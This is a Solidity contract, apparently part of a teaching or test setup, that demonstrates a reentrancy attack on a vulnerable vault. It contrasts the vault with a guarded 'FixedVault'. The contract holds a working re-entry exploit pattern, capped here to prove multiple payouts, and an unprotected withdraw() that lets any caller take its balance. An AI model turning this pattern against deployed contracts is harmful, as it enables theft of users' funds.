// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function balances(address user) external view returns (uint256);
}

/**
 * @title ReentrancyAttacker
 * @dev Malicious contract that exploits reentrancy in VulnerableVault.
 *
 * The attack deposits 3x the withdrawal amount, then calls withdraw() once.
 * Every time ETH arrives, receive() re-enters withdraw() - up to 2 extra
 * times. The re-entry cap keeps the accounting bounded (3 withdrawals of
 * `amount` exactly consume the 3x deposit) while still proving that a single
 * withdraw() call pays out multiple times.
 *
 * Against FixedVault the nested withdraw() reverts ("Reentrant call"), so
 * `reentriesSucceeded` stays at 0.
 */
contract ReentrancyAttacker {
    IVulnerableVault public target;
    uint256 public attackAmount;
    bool public attackInProgress;
    /// @dev Number of times receive() tried to re-enter withdraw()
    uint256 public reentryAttempts;
    /// @dev Number of nested withdraw() calls that actually paid out
    uint256 public reentriesSucceeded;
    /// @dev Vault's view of our balance while ETH was already in flight
    uint256 public balanceSeenDuringCallback;

    constructor(address _target) {
        target = IVulnerableVault(_target);
    }

    function attack(uint256 _amount) external payable {
        require(msg.value >= _amount * 3, "Need 3x amount");
        attackAmount = _amount;
        attackInProgress = true;
        reentryAttempts = 0;
        reentriesSucceeded = 0;
        balanceSeenDuringCallback = 0;

        // Deposit 3x the withdrawal amount
        target.deposit{value: _amount * 3}();
        // A single withdraw() call - reentrancy does the rest
        target.withdraw(_amount);

        attackInProgress = false;
    }

    // Fallback receives ETH and re-enters withdraw()
    receive() external payable {
        if (attackInProgress && reentryAttempts < 2) {
            reentryAttempts++;
            balanceSeenDuringCallback = target.balances(address(this));
            try target.withdraw(attackAmount) {
                reentriesSucceeded++;
            } catch {
                // Blocked by a guard, or not enough balance left
            }
        }
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    function withdraw() external {
        (bool sent, ) = msg.sender.call{value: address(this).balance}("");
        require(sent, "Transfer failed");
    }
}
